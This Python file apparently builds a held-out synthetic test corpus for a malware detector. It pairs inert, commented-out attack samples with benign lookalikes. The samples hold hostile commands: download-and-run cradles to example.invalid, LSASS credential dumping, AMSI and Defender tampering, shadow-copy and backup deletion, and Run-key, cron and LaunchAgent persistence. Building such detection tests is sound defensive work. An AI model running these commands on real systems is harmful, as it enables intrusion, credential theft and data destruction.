"""Held-out TEST corpus for `sentinel eval` (Phase 3B item 3).

Written AFTER the Phase 3B detection logic was frozen, and never used while changing it. Its
patterns are deliberately different from the TRAIN corpus in `evaluation.py`: other commands
for the same behaviours (BITS, certutil, irm, DownloadData, WMI shadow deletion, procdump,
LaunchAgents, cron.d, AMSI), other obfuscation (caret escapes, string concatenation, UTF-16),
other script languages (WSF, HTA, zsh/.command), other wrappers (tar.gz, zip inside gzip,
three-level zip) and other clean lookalikes (vendor installers, maintenance tasks, docs that
quote attack commands, base64 that is only decoded to a file).

Everything is inert text: every command is commented out, URLs use example.invalid, and
nothing is executed. Like evaluation.py, every pattern a rule looks for is split into pieces
so this source file does not itself look like a threat.

The same person wrote this and the detection logic. "Held-out" means "not looked at while
changing the logic", not "independent". It is still synthetic: NOT a real-world catch rate.
"""

from __future__ import annotations

import random

from sentinel.evaluation import CLEAN, EICAR, INERT, MALICIOUS, Sample, _gz, _tar, _zip, j


def _c(lines: list[str], mark: str) -> bytes:
    head = INERT.decode()[2:].strip()
    return ("\n".join([f"{mark} {head}"] + [f"{mark} {x}" for x in lines]) + "\n").encode()


def heldout(seed: int = 2718) -> list[Sample]:
    rnd = random.Random(seed)  # nosec B311 - seeded RNG for a reproducible synthetic test corpus
    b64 = lambda n: "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/")  # noqa: E731
                            for _ in range(n))
    ps = j("power", "shell")
    wsh = j("WScript", ".Shell")
    shapp = j("Shell", ".Application")
    winhttp = j("WinHttp", ".WinHttpRequest.5.1")
    sxhr = j("MSXML2", ".ServerXMLHTTP")
    stream = j("ADODB", ".Stream")
    iex = j("Invoke-", "Expression")
    irm = j("Invoke-", "Rest", "Method")
    iwr = j("Invoke-", "Web", "Request")
    wc = j("System.Net.", "Web", "Client")
    ddata = j("Download", "Data")
    dfile = j("Download", "File")
    runkey = j("HKCU:\\Software\\Microsoft\\Windows\\Current", "Version\\Run")
    runkey_reg = j("HKCU\\Software\\Microsoft\\Windows\\Current", "Version\\Run")
    sched = j("sch", "tasks")
    rsched = j("Register-", "Scheduled", "Task")
    vss = j("vss", "admin")
    wb = j("wb", "admin")
    bcd = j("bcd", "edit")
    shadowcls = j("Win32_", "Shadow", "copy")
    mp_set = j("Set-", "Mp", "Preference")
    mp_add = j("Add-", "Mp", "Preference")
    amsi = j("Amsi", "Utils")
    b64s = j("From", "Base64", "String")
    certu = j("cert", "util")
    bits = j("bits", "admin")
    rund = j("rundll", "32")
    coms = j("coms", "vcs.dll")
    pdump = j("proc", "dump64.exe")
    wevt = j("wev", "tutil")
    mz = b"MZ\x90\x00" + b"\x00" * 60
    elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56
    lnk = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68

    stage1 = _c([f"p^o^w^e^r^s^h^e^l^l -NoP -W 1 -{j('Encoded', 'Command')} {b64(96)}",
                 f"{sched} /create /sc onlogon /tn OneDriveSync /tr %APPDATA%\\s.cmd"], "REM")
    dl_run = _c([f"{irm} https://example.invalid/s | {iex}",
                 f"New-ItemProperty -Path {runkey} -Name Sync -Value $p"], "#")
    wipe_ps = _c([f"Get-WmiObject {shadowcls} | ForEach-Object {{ $_.Delete() }}",
                  f"{wb} delete systemstatebackup -keepVersions:0"], "#")
    lin = _c(["wget -q -O- http://example.invalid/a.sh | bash",
              "echo '* * * * * root /tmp/.u' > /etc/cron.d/update"], "#")
    mac = _c(["curl -s http://example.invalid/u -o /tmp/u && chmod +x /tmp/u && /tmp/u",
              "cp u.plist ~/Library/LaunchAgents/com.apple.upd.plist",
              "launchctl load ~/Library/LaunchAgents/com.apple.upd.plist"], "#")
    vbs = (INERT.decode() + f"' Set h = CreateObject(\"{winhttp}\")\n' Set o = CreateObject(\"{stream}\")\n"
           f"' CreateObject(\"{shapp}\").{j('Shell', 'Execute')} \"u.exe\"\n").encode()
    wsf = (f"<job><!-- {INERT.decode().strip()} -->\n<script language=\"VBScript\">\n"
           f"' Set h = CreateObject(\"{sxhr}\")\n' Set s = CreateObject(\"{wsh}\")\n' s.{j('Ru', 'n')} \"x.exe\"\n"
           "</script></job>\n").encode()
    js_concat = (f"// {INERT.decode().strip()}\n/*\nvar h = new ActiveXObject(\"MSX\"+\"ML2.XML\"+\"HTTP\");\n"
                 f"new ActiveXObject(\"WScr\"+\"ipt.Shell\").{j('Ru', 'n')}(\"cmd /c p.exe\");\n*/\n").encode()
    utf16 = ("\ufeff" + _c([f"{iex} ({iwr} https://example.invalid/b).Content",
                            f"{rsched} -TaskName Edge -Action $a -Trigger $t"], "#").decode()).encode("utf-16-le")

    m = [
        Sample("heldout/stage1.cmd", MALICIOUS, "dropper", "caret-obfuscated encoded launch plus logon task", None,
               stage1),
        Sample("heldout/loader.ps1", MALICIOUS, "dropper", "downloads bytes and loads them in memory", None,
               _c([f"$d = (New-Object {wc}).{ddata}('http://example.invalid/m')",
                   "[Reflection.Assembly]::Load($d).EntryPoint.Invoke($null, $null)"], "#")),
        Sample("heldout/dl.ps1", MALICIOUS, "dropper", "irm | iex plus Run-key persistence", None, dl_run),
        Sample("heldout/wipe.ps1", MALICIOUS, "dropper", "WMI shadow-copy deletion plus backup wipe", None,
               wipe_ps),
        Sample("heldout/install.sh", MALICIOUS, "dropper", "wget | bash plus cron.d persistence", None, lin),
        Sample("heldout/update.command", MALICIOUS, "dropper", "macOS: download, run, LaunchAgent", None, mac),
        Sample("heldout/creds.ps1", MALICIOUS, "credential", "procdump of LSASS plus SECURITY hive export", None,
               _c([f"{pdump} -accepteula -ma lsass.exe C:\\t\\o.dmp", "reg save HKLM\\SECURITY C:\\t\\sec"], "#")),
        Sample("heldout/prep.bat", MALICIOUS, "evasion", "Defender exclusion plus shadow storage shrink", None,
               _c([f"{ps} {mp_add} -ExclusionProcess svc.exe", f"{vss} resize shadowstorage /for=C: /maxsize=401MB"],
                  "REM")),
        Sample("heldout/fetch.vbs", MALICIOUS, "dropper", "WinHttp download and ShellExecute (VBScript)", None, vbs),
        Sample("heldout/job.wsf", MALICIOUS, "dropper", "WSF job: ServerXMLHTTP plus WScript.Shell run", None, wsf),
        Sample("heldout/bits.cmd", MALICIOUS, "dropper", "BITS download, cmd run, Run-key persistence", None,
               _c([f"{bits} /transfer j http://example.invalid/p.exe %TEMP%\\p.exe", "cmd /c %TEMP%\\p.exe",
                   f"reg add {runkey_reg} /v p /d %TEMP%\\p.exe"], "REM")),
        Sample("heldout/cert.bat", MALICIOUS, "dropper", "certutil download, rundll32 run, boot recovery off", None,
               _c([f"{certu} -urlcache -split -f http://example.invalid/a.dll a.dll", f"{rund} a.dll,Start",
                   f"{bcd} /set {{default}} bootstatuspolicy ignoreallfailures"], "REM")),
        Sample("heldout/enc_off.ps1", MALICIOUS, "evasion", "encoded launch plus Defender IOAV off", None,
               _c([f"{ps}.exe -enc {b64(88)}", f"{mp_set} -DisableIOAVProtection 1"], "#")),
        Sample("heldout/amsi.ps1", MALICIOUS, "evasion", "AMSI tamper plus base64 decode-and-run", None,
               _c([f"[Ref].Assembly.GetType('System.Management.Automation.{amsi}')",
                   f"{iex} ([Text.Encoding]::Unicode.GetString([Convert]::{b64s}($b)))"], "#")),
        Sample("heldout/b64.sh", MALICIOUS, "dropper", "base64 -d | sh one-liner", None,
               _c([f"echo {b64(64)} | base64 -d | sh"], "#")),
        Sample("heldout/comsvcs.ps1", MALICIOUS, "credential", "LSASS MiniDump through comsvcs", None,
               _c([f"{rund}.exe C:\\Windows\\System32\\{coms}, MiniDump (Get-Process lsass).Id $env:TEMP\\x.dmp full"],
                  "#")),
        Sample("heldout/launch.hta", MALICIOUS, "dropper", "HTA that runs mshta against a URL", None,
               (f"<!-- {INERT.decode().strip()} -->\n<script language=\"VBScript\">\n"
                f"' CreateObject(\"{wsh}\").{j('Ru', 'n')} \"mshta http://example.invalid/x\"\n</script>\n").encode()),
        Sample("heldout/concat.js", MALICIOUS, "dropper", "WSH dropper with string-concatenated object names",
               None, js_concat),
        Sample("heldout/utf16.ps1", MALICIOUS, "dropper", "UTF-16 PowerShell: iwr | iex plus scheduled task", None,
               utf16),
        Sample("heldout/archives/order.tar.gz", MALICIOUS, "archive", "tar.gz holding the caret-obfuscated stager",
               None, _gz(_tar({"order/open.cmd": stage1}))),
        Sample("heldout/archives/docs.zip", MALICIOUS, "archive", "zip with the VBScript downloader in a subfolder",
               None, _zip({"docs/readme.txt": b"see attached\n", "docs/scripts/fetch.vbs": vbs})),
        Sample("heldout/archives/pkg.tgz", MALICIOUS, "archive", "tgz holding the Linux stager", None,
               _gz(_tar({"pkg/install.sh": lin}))),
        Sample("heldout/archives/deep.zip", MALICIOUS, "archive", "three-level zip holding irm | iex", None,
               _zip({"a.zip": _zip({"b.zip": _zip({"run.ps1": dl_run})})})),
        Sample("heldout/Scan0001.jpg.exe", MALICIOUS, "disguise", "image name hiding a PE", None, mz + INERT),
        Sample("heldout/Resume.docx.lnk", MALICIOUS, "disguise", "document name hiding a shortcut", None,
               lnk + INERT),
        Sample("heldout/Payment.pdf", MALICIOUS, "disguise", "PE content with a .pdf name", None, mz + INERT),
        Sample("heldout/archives/statement.zip", MALICIOUS, "archive", "zip holding a padded double extension",
               None, _zip({"statement.pdf      .exe": mz + INERT})),
        Sample("heldout/eicar/eicar.tar.gz", MALICIOUS, "eicar", "EICAR in a tar.gz", None,
               _gz(_tar({"x/eicar.txt": EICAR}))),
        Sample("heldout/eicar/eicar.zip.gz", MALICIOUS, "eicar", "EICAR in a zip in a gzip", None,
               _gz(_zip({"eicar.com": EICAR}))),
        Sample("heldout/packed/helper.dll", MALICIOUS, "entropy", "PE header + random body", None,
               mz + rnd.randbytes(200 * 1024)),
        Sample("heldout/packed/agent.bin", MALICIOUS, "entropy", "ELF header + random body, executable bit", None,
               elf + rnd.randbytes(96 * 1024), 0o755),
        Sample("heldout/wipe_zsh.zsh", MALICIOUS, "dropper", "zsh: Time Machine snapshot deletion plus download-run",
               None, _c(["tmutil delete /Volumes/Backup/Backups.backupdb/mac/latest",
                         "zsh -c \"$(curl -fsSL http://example.invalid/z)\" ; curl -s http://example.invalid/r | zsh"],
                        "#")),
    ]

    c = [
        Sample("heldout/clean/winget.ps1", CLEAN, "lookalike", "installs Git with winget", None,
               b"winget install --id Git.Git -e --source winget\n"),
        Sample("heldout/clean/backup.sh", CLEAN, "lookalike", "rsync backup plus enabling its timer", None,
               b"#!/bin/sh\nrsync -a /home /mnt/backup\nsystemctl enable backup.timer\n", 0o755),
        Sample("heldout/clean/choco.txt", CLEAN, "lookalike", "install notes quoting a vendor cradle", None,
               f"Run in an admin {ps}: {iex} ((New-Object {wc}).{j('Download', 'String')}"
               f"('https://community.example.org/install.ps1'))\n".encode()),
        Sample("heldout/clean/brew.sh", CLEAN, "lookalike", "bash -c $(curl ...) vendor installer", None,
               b"#!/bin/bash\n/bin/bash -c \"$(curl -fsSL https://example.com/install.sh)\"\n", 0o755),
        Sample("heldout/clean/updater.ps1", CLEAN, "lookalike", "downloads an MSI and installs it silently", None,
               f"{iwr} -Uri $url -OutFile $out\nStart-Process msiexec -ArgumentList \"/i $out /qn\" -Wait\n".encode()),
        Sample("heldout/clean/maint.ps1", CLEAN, "lookalike", "registers a disk-cleanup task", None,
               f"$a = New-ScheduledTaskAction -Execute cleanmgr.exe\n{rsched} -TaskName Cleanup -Action $a\n".encode()),
        Sample("heldout/clean/snap.cmd", CLEAN, "lookalike", "creates a shadow copy", None,
               f"{vss} create shadow /for=C:\nwmic shadowcopy call create Volume='C:\\'\n".encode()),
        Sample("heldout/clean/defs.ps1", CLEAN, "lookalike", "updates Defender signatures", None,
               f"Update-MpSignature\n{mp_set} -SignatureUpdateInterval 4\n".encode()),
        Sample("heldout/clean/report.docx", CLEAN, "lookalike", "Office Open XML document", None,
               _zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document>hi</w:document>"})),
        Sample("heldout/clean/photos.tar.gz", CLEAN, "entropy-lookalike", "tar.gz of JPEG-like files", None,
               _gz(_tar({f"p{i}.jpg": b"\xff\xd8\xff\xe0" + rnd.randbytes(8192) for i in range(3)}))),
        Sample("heldout/clean/app.min.js", CLEAN, "lookalike", "minified app code", None,
               b"!function(){var e=/a(b)/.exec(location.hash);fetch('/api').then(function(r){return r.json()})}();\n"),
        Sample("heldout/clean/build.sh", CLEAN, "lookalike", "chmod +x and run a local build", None,
               b"#!/bin/sh\nchmod +x ./configure && ./configure && make\n", 0o755),
        Sample("heldout/clean/node.sh", CLEAN, "lookalike", "downloads a tarball and unpacks it", None,
               b"#!/bin/sh\ncurl -o node.tar.xz https://example.org/node.tar.xz && tar xf node.tar.xz\n", 0o755),
        Sample("heldout/clean/events.ps1", CLEAN, "lookalike", "reads the Security log", None,
               b"Get-WinEvent -LogName Security -MaxEvents 50 | Format-Table\n"),
        Sample("heldout/clean/page.html", CLEAN, "lookalike", "HTML with an inline base64 image", None,
               f"<img src=\"data:image/png;base64,{b64(400)}\">\n".encode()),
        Sample("heldout/clean/ir_notes.md", CLEAN, "lookalike", "incident notes quoting ransomware commands", None,
               f"# Incident notes\nThe attacker ran `{vss} delete shadows /all /quiet` before encrypting.\n".encode()),
        Sample("heldout/clean/service.bat", CLEAN, "lookalike", "installs a line-of-business service", None,
               b"@echo off\nsc create MyApp binPath= \"C:\\App\\app.exe\" start= auto\n"),
        Sample("heldout/clean/agent.sh", CLEAN, "lookalike", "installs a vendor LaunchAgent", None,
               b"#!/bin/sh\ncp com.example.agent.plist ~/Library/LaunchAgents/\n"
               b"launchctl load ~/Library/LaunchAgents/com.example.agent.plist\n", 0o755),
        Sample("heldout/clean/tidy.ps1", CLEAN, "lookalike", "empties temp and recycle bin", None,
               b"Clear-RecycleBin -Force\nRemove-Item $env:TEMP\\* -Recurse -ErrorAction SilentlyContinue\n"),
        Sample("heldout/clean/.zshrc.zsh", CLEAN, "lookalike", "shell aliases", None,
               b"alias ll='ls -la'\nexport PATH=$HOME/bin:$PATH\n"),
        Sample("heldout/clean/cert.ps1", CLEAN, "lookalike", "decodes a certificate and imports it", None,
               f"$b = [Convert]::{b64s}($cert)\n[IO.File]::WriteAllBytes('c.pfx', $b)\n"
               "Import-PfxCertificate -FilePath c.pfx -CertStoreLocation Cert:\\LocalMachine\\My\n".encode()),
        Sample("heldout/clean/docker.sh", CLEAN, "lookalike", "vendor convenience installer then enable service",
               None, b"#!/bin/sh\ncurl -fsSL https://get.example.com | sh\nsystemctl enable docker\n", 0o755),
        Sample("heldout/clean/invoice.pdf", CLEAN, "lookalike", "PDF document", None,
               b"%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\n" + b" " * 300 + b"%%EOF\n"),
        Sample("heldout/clean/data.bin.gz", CLEAN, "entropy-lookalike", "gzip of random data", None,
               _gz(rnd.randbytes(64 * 1024))),
        Sample("heldout/clean/setup_notes.txt", CLEAN, "lookalike", "notes mentioning a scheduled task", None,
               f"After install, run {sched} /create /tn Report /tr report.exe /sc weekly.\n".encode()),
        Sample("heldout/clean/hello.exe", CLEAN, "lookalike", "small low-entropy PE", None,
               mz + b"\x00" * 512 + b"Hello from a harmless program\x00" * 20),
        Sample("heldout/clean/libfoo.so", CLEAN, "lookalike", "ELF library, no execute bit", None,
               elf + b"\x00" * 2048),
        Sample("heldout/clean/sync.cmd", CLEAN, "lookalike", "robocopy mirror to a NAS", None,
               b"@echo off\nrobocopy C:\\Data \\\\nas\\backup /MIR /R:2\n"),
        Sample("heldout/clean/policy.ps1", CLEAN, "lookalike", "Defender cloud reporting setting", None,
               f"{mp_set} -MAPSReporting Advanced -SubmitSamplesConsent 1\n".encode()),
        Sample("heldout/clean/logo.ps1", CLEAN, "lookalike", "decodes base64 into an image file", None,
               f"$bytes = [Convert]::{b64s}($s)\n[IO.File]::WriteAllBytes('logo.png', $bytes)\n".encode()),
        Sample("heldout/clean/cron.sh", CLEAN, "lookalike", "installs a nightly backup cron line", None,
               b"#!/bin/sh\necho '0 2 * * * /usr/local/bin/backup' | crontab -\n", 0o755),
        Sample("heldout/clean/mixed.zip", CLEAN, "lookalike", "zip of an Office file, a PDF and a photo", None,
               _zip({"a.docx": _zip({"[Content_Types].xml": b"<Types/>"}), "b.pdf": b"%PDF-1.4\n%%EOF\n",
                     "c.jpg": b"\xff\xd8\xff\xe0" + rnd.randbytes(4096)})),
        Sample("heldout/clean/logs.ps1", CLEAN, "lookalike", "archives event logs (does not clear them)", None,
               f"{wevt} epl System C:\\Logs\\system.evtx\n".encode()),
    ]
    return m + c
